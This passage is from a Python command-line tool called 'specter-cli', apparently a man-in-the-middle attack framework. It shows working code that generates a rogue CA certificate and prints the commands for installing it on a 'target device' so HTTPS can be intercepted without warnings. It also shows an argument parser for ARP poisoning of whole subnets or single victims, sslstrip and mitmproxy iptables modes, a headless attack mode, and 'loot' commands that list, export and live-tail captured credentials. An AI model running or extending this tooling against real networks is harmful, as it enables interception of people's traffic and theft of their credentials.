            _info("mitmproxy will use its built-in self-signed CA (victims see cert warning).")

    elif args.ca_action == "generate":
        try:
            from cryptography import x509
            from cryptography.x509.oid import NameOID
            from cryptography.hazmat.primitives import hashes, serialization
            from cryptography.hazmat.primitives.asymmetric import rsa
            from cryptography.hazmat.backends import default_backend
            import datetime as _dt
        except ImportError:
            _err("'cryptography' package not installed. Run: pip install cryptography")
            sys.exit(1)

        cn      = args.cn
        org     = args.org
        country = args.country[:2].upper()
        days    = min(args.days, 1826)
        bits    = getattr(args, "bits", 4096)

        _info(f"Generating {bits}-bit RSA CA certificate  CN={cn}  O={org}  valid={days}d...")

        private_key = rsa.generate_private_key(
            public_exponent=65537, key_size=bits, backend=default_backend()
        )
        subject = issuer = x509.Name([
            x509.NameAttribute(NameOID.COUNTRY_NAME,      country),
            x509.NameAttribute(NameOID.ORGANIZATION_NAME, org),
            x509.NameAttribute(NameOID.COMMON_NAME,       cn),
        ])
        now  = _dt.datetime.utcnow()
        cert = (
            x509.CertificateBuilder()
            .subject_name(subject).issuer_name(issuer)
            .public_key(private_key.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(now)
            .not_valid_after(now + _dt.timedelta(days=days))
            .add_extension(x509.BasicConstraints(ca=True, path_length=0), critical=True)
            .add_extension(x509.KeyUsage(
                digital_signature=True, content_commitment=False,
                key_encipherment=False, data_encipherment=False,
                key_agreement=False, key_cert_sign=True, crl_sign=True,
                encipher_only=False, decipher_only=False,
            ), critical=True)
            .add_extension(
                x509.SubjectKeyIdentifier.from_public_key(private_key.public_key()),
                critical=False,
            )
            .sign(private_key, hashes.SHA256(), default_backend())
        )

        cert_pem = cert.public_bytes(serialization.Encoding.PEM)
        key_pem  = private_key.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.TraditionalOpenSSL,
            encryption_algorithm=serialization.NoEncryption(),
        )

        save_dir  = config.LOG_DIR
        cert_path = os.path.join(save_dir, "operator-ca.crt")
        key_path  = os.path.join(save_dir, "operator-ca.key")

        with open(cert_path, "wb") as f: f.write(cert_pem)
        with open(key_path,  "wb") as f: f.write(key_pem)

        db.set_setting("ca_cert_path", cert_path)
        db.set_setting("ca_key_path",  key_path)
        config.MITM_CA_CERT = cert_path
        config.MITM_CA_KEY  = key_path

        _ok(f"CA certificate generated")
        _info(f"Cert : {cert_path}")
        _info(f"Key  : {key_path}")

        # Optionally also write to a user-specified output location
        if args.output:
            out_crt = args.output if args.output.endswith(".crt") else args.output + ".crt"
            out_key = args.output.replace(".crt", "") + ".key"
            with open(out_crt, "wb") as f: f.write(cert_pem)
            with open(out_key, "wb") as f: f.write(key_pem)
            _ok(f"Also written to: {out_crt}  +  {out_key}")

        print()
        _warn("Install on target device to intercept HTTPS with no browser warning:")
        print(f"  {dim('Linux  :')}  sudo cp operator-ca.crt /usr/local/share/ca-certificates/ && sudo update-ca-certificates")
        print(f"  {dim('Windows:')}  certutil -addstore -f \"ROOT\" operator-ca.crt")
        print(f"  {dim('macOS  :')}  sudo security add-trusted-cert -d -r trustRoot -k /Library/Keychains/System.keychain operator-ca.crt")
        print()

    elif args.ca_action == "set":
        if not os.path.exists(args.cert):
            _err(f"Certificate file not found: {args.cert}")
            sys.exit(1)
        if not os.path.exists(args.key):
            _err(f"Key file not found: {args.key}")
            sys.exit(1)
        db.set_setting("ca_cert_path", args.cert)
        db.set_setting("ca_key_path",  args.key)
        config.MITM_CA_CERT = args.cert
        config.MITM_CA_KEY  = args.key
        _ok(f"CA certificate set")
        _info(f"Cert : {args.cert}")
        _info(f"Key  : {args.key}")

    elif args.ca_action == "delete":
        cert_path = db.get_setting("ca_cert_path")
        key_path  = db.get_setting("ca_key_path")
        for path in (cert_path, key_path):
            if path and os.path.exists(path):
                try:
                    os.remove(path)
                    _ok(f"Deleted: {path}")
                except OSError as exc:
                    _warn(f"Could not delete {path}: {exc}")
        db.set_setting("ca_cert_path", "")
        db.set_setting("ca_key_path",  "")
        config.MITM_CA_CERT = ""
        config.MITM_CA_KEY  = ""
        _ok("CA certificate removed from configuration.")


# ── Subcommand: config ────────────────────────────────────────────────────────

def cmd_config(args: argparse.Namespace) -> None:
    """View or set runtime configuration stored in the Settings table."""
    db = dbmgr()

    if args.config_action == "show":
        rows = [
            ["SPECTER_DB",            config.DB_PATH],
            ["SPECTER_HOST",          config.GUI_HOST],
            ["SPECTER_PORT",          str(config.GUI_PORT)],
            ["SPECTER_SECRET",        "(set)" if config.SECRET_KEY != "change-me-before-production" else red("DEFAULT - CHANGE THIS")],
            ["SPECTER_PASSWORD_HASH", "(set)" if config.PASSWORD_HASH else yellow("(not set - no-password mode)")],
            ["SPECTER_LOG_LEVEL",     config.LOG_LEVEL],
            ["SPECTER_LOG_DIR",       config.LOG_DIR],
            ["SPECTER_CA_CERT",       config.MITM_CA_CERT or dim("(none)")],
            ["SPECTER_CA_KEY",        config.MITM_CA_KEY  or dim("(none)")],
            ["SPECTER_POLL",          str(config.JOB_POLL_INTERVAL) + "s"],
        ]
        # DB-persisted settings
        try:
            rows.append(["db:gateway", db.get_setting("gateway") or dim("(not set)")])
        except Exception:
            pass
        print()
        _table(["Setting", "Value"], rows)
        print()
        _info("Override any setting via environment variable before launching.")
        _info("Example: SPECTER_PORT=9090 specter-cli attack start --gateway 10.0.0.1")
        print()

    elif args.config_action == "set":
        db.set_setting(args.key, args.value)
        _ok(f"Settings['{args.key}'] = '{args.value}'")
        _info("Note: only keys stored in the Settings table persist. Config env vars apply at startup only.")

    elif args.config_action == "get":
        val = db.get_setting(args.key)
        if val is None:
            _warn(f"Key '{args.key}' not found in Settings table.")
        else:
            print(f"  {cyan(args.key)} = {bold(val)}")

    elif args.config_action == "passwd":
        try:
            import bcrypt
        except ImportError:
            _err("'bcrypt' not installed. Run: pip install bcrypt")
            sys.exit(1)
        import getpass
        pw  = getpass.getpass("  New password: ").encode()
        pw2 = getpass.getpass("  Confirm:      ").encode()
        if pw != pw2:
            _err("Passwords do not match.")
            sys.exit(1)
        hashed = bcrypt.hashpw(pw, bcrypt.gensalt()).decode()
        print()
        _ok("Password hash generated. Set it as your environment variable:")
        print(f"\n  export SPECTER_PASSWORD_HASH='{hashed}'\n")
        _info("Add the above line to your ~/.bashrc or ~/.zshrc to make it permanent.")


# ── Argument parser assembly ──────────────────────────────────────────────────

def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="specter-cli",
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--version", action="version", version=f"Specter {__version__}")
    parser.add_argument(
        "--no-banner", action="store_true", default=False,
        help="Suppress the ASCII banner",
    )

    sub = parser.add_subparsers(dest="command", metavar="<command>")
    sub.required = True

    # ── init ─────────────────────────────────────────────────────────────────
    p_init = sub.add_parser("init", help="Initialise the attack database")
    p_init.add_argument("--reset", action="store_true",
                        help="Drop existing DB and recreate from schema (destroys all data)")
    p_init.set_defaults(func=cmd_init)

    # ── engine ───────────────────────────────────────────────────────────────
    p_eng = sub.add_parser("engine", help="Manage the MITM job engine (mitmserver)")
    eng_sub = p_eng.add_subparsers(dest="engine_action", metavar="<action>")
    eng_sub.required = True
    e_start = eng_sub.add_parser("start",  help="Start mitmserver in background")
    e_start.add_argument("--log-level", default="INFO",
                         choices=["DEBUG","INFO","WARNING","ERROR"])
    eng_sub.add_parser("stop",   help="Stop the running mitmserver")
    eng_sub.add_parser("status", help="Show engine and job status")
    p_eng.set_defaults(func=cmd_engine)

    # ── attack ───────────────────────────────────────────────────────────────
    p_atk = sub.add_parser("attack",
        help="High-level attack control (activate all jobs + engine)",
        description=(
            "One-command attack management.\n\n"
            "  start: configure iptables (optional), activate all DB jobs, start engine.\n"
            "  stop:  deactivate all jobs, stop engine, re-ARP network.\n"
            "  status: print engine + job state summary.\n"
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    atk_sub = p_atk.add_subparsers(dest="attack_action", metavar="<action>")
    atk_sub.required = True
    a_start = atk_sub.add_parser("start", help="Start the full attack stack")
    a_start.add_argument("-g", "--gateway", metavar="IP",
                         help="Network gateway IP (stored in DB for cleanup)")
    a_start.add_argument("--iptables", metavar="MODE",
                         choices=["sslstrip", "mitmproxy"],
                         help="Configure iptables before starting (requires root)")
    atk_sub.add_parser("stop",   help="Stop all jobs and the engine")
    atk_sub.add_parser("status", help="Print attack state summary")

    a_headless = atk_sub.add_parser("headless",
        help="Run the full attack stack in one blocking process (Ctrl+C to stop cleanly)",
        description=(
            "Headless attack mode -- no browser, no GUI, one command.\n\n"
            "Starts iptables (optional), activates all DB jobs, launches the engine,\n"
            "optionally starts ARP poisoning, then prints live loot to the terminal.\n"
            "Ctrl+C stops everything and re-ARPs the network cleanly.\n\n"
            "Typical usage on Kali:\n"
            "  specter-cli attack headless -g 192.168.1.1 --arp-mode all \\\n"
            "                              --iptables sslstrip\n"
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    a_headless.add_argument("-g", "--gateway", metavar="IP", required=False,
                            help="Network gateway IP (required)")
    a_headless.add_argument("--iptables", metavar="MODE",
                            choices=["sslstrip", "mitmproxy"],
                            help="Configure iptables before starting (requires root)")
    a_headless.add_argument("--arp-mode", metavar="MODE",
                            choices=["all", "host"],
                            help="Start ARP poisoning: 'all' (entire subnet) or 'host' (single target)")
    a_headless.add_argument("--arp-target", metavar="IP",
                            help="Target IP for --arp-mode=host")
    a_headless.add_argument("--arp-rate", type=int, default=15, metavar="SECS",
                            help="Seconds between ARP packets (default: 15)")
    a_headless.add_argument("--status-interval", type=float, default=3.0, metavar="SECS",
                            help="How often to print new loot in the status loop (default: 3)")
    p_atk.set_defaults(func=cmd_attack)

    # ── arp ──────────────────────────────────────────────────────────────────
    p_arp = sub.add_parser("arp", help="ARP cache poisoning vectors")
    arp_sub = p_arp.add_subparsers(dest="arp_action", metavar="<action>")
    arp_sub.required = True

    a_all = arp_sub.add_parser("poison-all",
        help="Poison entire /24 subnet (foreground, Ctrl+C to stop)")
    a_all.add_argument("gateway", metavar="GATEWAY", help="Gateway IP  e.g. 192.168.1.1")
    a_all.add_argument("-r", "--rate", type=int, default=15, metavar="SECONDS",
                       help="Seconds between ARP bursts (default: 15)")

    a_one = arp_sub.add_parser("poison-host",
        help="Poison a single target host (foreground)")
    a_one.add_argument("target",  metavar="TARGET",  help="Victim IP")
    a_one.add_argument("gateway", metavar="GATEWAY", help="Gateway IP")
    a_one.add_argument("-r", "--rate", type=int, default=15, metavar="SECONDS",
                       help="Seconds between ARP packets (default: 15)")

    a_rearp = arp_sub.add_parser("rearp", help="Restore victim ARP caches")
    a_rearp.add_argument("gateway", metavar="GATEWAY", help="Gateway IP")

    a_scan = arp_sub.add_parser("scan", help="Discover live hosts on the /24 subnet")
    a_scan.add_argument("gateway", metavar="GATEWAY",
                        help="Any IP in the target subnet (e.g. 192.168.1.1)")

    p_arp.set_defaults(func=cmd_arp)

    # ── jobs ─────────────────────────────────────────────────────────────────
    p_job = sub.add_parser("jobs", help="Manage attack jobs in the database")
    job_sub = p_job.add_subparsers(dest="jobs_action", metavar="<action>")
    job_sub.required = True

    j_list = job_sub.add_parser("list", help="List all jobs")
    j_list.add_argument("--format", choices=["table","json","csv"], default="table")

    j_add = job_sub.add_parser("add", help="Add a job (from preset or custom)")
    j_add.add_argument("--preset", metavar="NAME",
                       help=f"Built-in preset. Run 'specter-cli jobs presets' to list all.")
    j_add.add_argument("--key",  metavar="CMDKEY", help="CmdKey  e.g. arpPoison.poisonAll")
    j_add.add_argument("--args", metavar="CMDARGS", help="CmdArgs e.g. '192.168.1.1,15'")
    j_add.add_argument("--name", metavar="LABEL",  help="Human-readable job name")
    j_add.add_argument("--type", metavar="TYPE",
                       choices=["feed","consumer","vector",""],
                       default="", help="Job type tag")

    j_act = job_sub.add_parser("activate",   help="Set a job Active=1")
    j_act.add_argument("id", type=int, metavar="ID")
    j_deact = job_sub.add_parser("deactivate", help="Set a job Active=0")
    j_deact.add_argument("id", type=int, metavar="ID")
    j_del = job_sub.add_parser("delete", help="Remove a job from the database")
    j_del.add_argument("id", type=int, metavar="ID")
    j_del.add_argument("-y", "--yes", action="store_true", help="Skip confirmation")

    j_run = job_sub.add_parser("run",
        help="Directly execute a job right now (bypasses mitmserver poll cycle)")
    j_run.add_argument("id", type=int, metavar="ID",
                       help="Job ID to run (see 'jobs list')")

    j_stop = job_sub.add_parser("stop",
        help="Send SIGTERM to a running job by its recorded PID")
    j_stop.add_argument("id", type=int, metavar="ID",
                        help="Job ID to stop")

    job_sub.add_parser("presets", help="List all built-in job presets")
    p_job.set_defaults(func=cmd_jobs)

    # ── loot ─────────────────────────────────────────────────────────────────
    p_loot = sub.add_parser("loot", help="View, export, and monitor captured credentials")
    loot_sub = p_loot.add_subparsers(dest="loot_action", metavar="<action>")
    loot_sub.required = True

    l_list = loot_sub.add_parser("list", help="Print the loot table")
    l_list.add_argument("-n", "--limit", type=int, default=200, metavar="N",
                        help="Max entries to show (default: 200)")
    l_list.add_argument("--new-only", action="store_true",
                        help="Show only new (unseen) entries")
    l_list.add_argument("--type", metavar="FILTER",
                        help="Filter by type/protocol keyword  e.g. 'password' or 'Bearer'")
    l_list.add_argument("--format", choices=["table","json","csv"], default="table")

    l_exp = loot_sub.add_parser("export", help="Export all loot to CSV")
    l_exp.add_argument("-o", "--output", metavar="FILE",
                       help="Output filename (default: specter-loot-<timestamp>.csv)")

    l_watch = loot_sub.add_parser("watch",
        help="Live tail - print new loot entries as they arrive")
    l_watch.add_argument("-i", "--interval", type=float, default=2.0, metavar="SECS",
                         help="Poll interval in seconds (default: 2)")
    l_watch.add_argument("-t", "--tail", type=int, default=10, metavar="N",
                         help="Show last N existing entries on start (default: 10, 0=none)")

    l_clear = loot_sub.add_parser("clear", help="Delete all loot entries")
    l_clear.add_argument("-y","--yes", action="store_true", help="Skip confirmation")

    l_seen = loot_sub.add_parser("seen", help="Mark a loot entry as seen")
    l_seen.add_argument("id", type=int, metavar="ID")

    p_loot.set_defaults(func=cmd_loot)

    # ── hosts ─────────────────────────────────────────────────────────────────
    p_hosts = sub.add_parser("hosts", help="List discovered hosts")
    p_hosts.add_argument("--format", choices=["table","json","csv"], default="table")
    p_hosts.set_defaults(func=cmd_hosts)

    # ── scan ─────────────────────────────────────────────────────────────────
    p_scan = sub.add_parser("scan",
        help="Passive network defense intelligence scan (802.1X / EDR / ARP mon)")
    p_scan.add_argument("-d", "--duration", type=int, default=12, metavar="SECONDS",
                        help="Sniff duration in seconds (default: 12, max: 30)")
    p_scan.add_argument("--format", choices=["table","json"], default="table")
    p_scan.set_defaults(func=cmd_scan)

    # ── ca ────────────────────────────────────────────────────────────────────
    p_ca = sub.add_parser("ca", help="CA certificate management")
    ca_sub = p_ca.add_subparsers(dest="ca_action", metavar="<action>")
    ca_sub.required = True

    ca_sub.add_parser("status", help="Show whether a CA cert is configured")

    c_gen = ca_sub.add_parser("generate", help="Generate a new operator CA certificate")
    c_gen.add_argument("--cn",      default="Specter Operator CA", metavar="CN",
                       help="Common Name  (default: 'Specter Operator CA')")
    c_gen.add_argument("--org",     default="Red Team",            metavar="ORG",
                       help="Organisation (default: 'Red Team')")
    c_gen.add_argument("--country", default="US",                  metavar="CC",
                       help="2-letter country code (default: US)")
    c_gen.add_argument("--days",    type=int, default=825,         metavar="N",
                       help="Validity in days (default: 825, max: 1826)")
    c_gen.add_argument("--bits",    type=int, default=4096,        metavar="N",
                       choices=[2048, 4096],
                       help="RSA key size in bits (default: 4096, use 2048 for speed)")
    c_gen.add_argument("-o", "--output", metavar="BASENAME",
                       help="Also write cert/key to <BASENAME>.crt and <BASENAME>.key")

    c_set = ca_sub.add_parser("set", help="Point to an existing cert + key (no upload)")
    c_set.add_argument("cert", metavar="CERT", help="Path to certificate PEM")
    c_set.add_argument("key",  metavar="KEY",  help="Path to private key PEM")

    ca_sub.add_parser("delete", help="Remove the configured CA certificate")
    p_ca.set_defaults(func=cmd_ca)

    # ── config ────────────────────────────────────────────────────────────────
    p_cfg = sub.add_parser("config", help="View / set runtime configuration")
    cfg_sub = p_cfg.add_subparsers(dest="config_action", metavar="<action>")
    cfg_sub.required = True

    cfg_sub.add_parser("show", help="Print all current configuration values")

    c_set_cfg = cfg_sub.add_parser("set", help="Set a Settings-table key-value pair")
    c_set_cfg.add_argument("key",   metavar="KEY")
    c_set_cfg.add_argument("value", metavar="VALUE")

    c_get_cfg = cfg_sub.add_parser("get", help="Get a single Settings-table value")
    c_get_cfg.add_argument("key", metavar="KEY")

    cfg_sub.add_parser("passwd",
        help="Interactively generate a bcrypt password hash for SPECTER_PASSWORD_HASH")

    p_cfg.set_defaults(func=cmd_config)

    return parser


# ── Entry point ───────────────────────────────────────────────────────────────

def main() -> None:
    # Silence library noise from scapy / mitmproxy on import
    logging.getLogger("scapy.runtime").setLevel(logging.ERROR)
    logging.getLogger("scapy.loading").setLevel(logging.ERROR)

    parser = build_parser()
    args   = parser.parse_args()

    # Banner (suppress for machine-readable outputs)
    no_banner_cmds = {"loot", "hosts", "scan"} if hasattr(args, "format") else set()
    if not args.no_banner and getattr(args, "format", "table") == "table":
        _banner()

    # Auto-init DB if it doesn't exist yet
    if not os.path.exists(config.DB_PATH):
        _warn(f"Database not found at {config.DB_PATH} - initialising...")
        _init_db(reset=False)

    # Dispatch
    args.func(args)


if __name__ == "__main__":
    main()
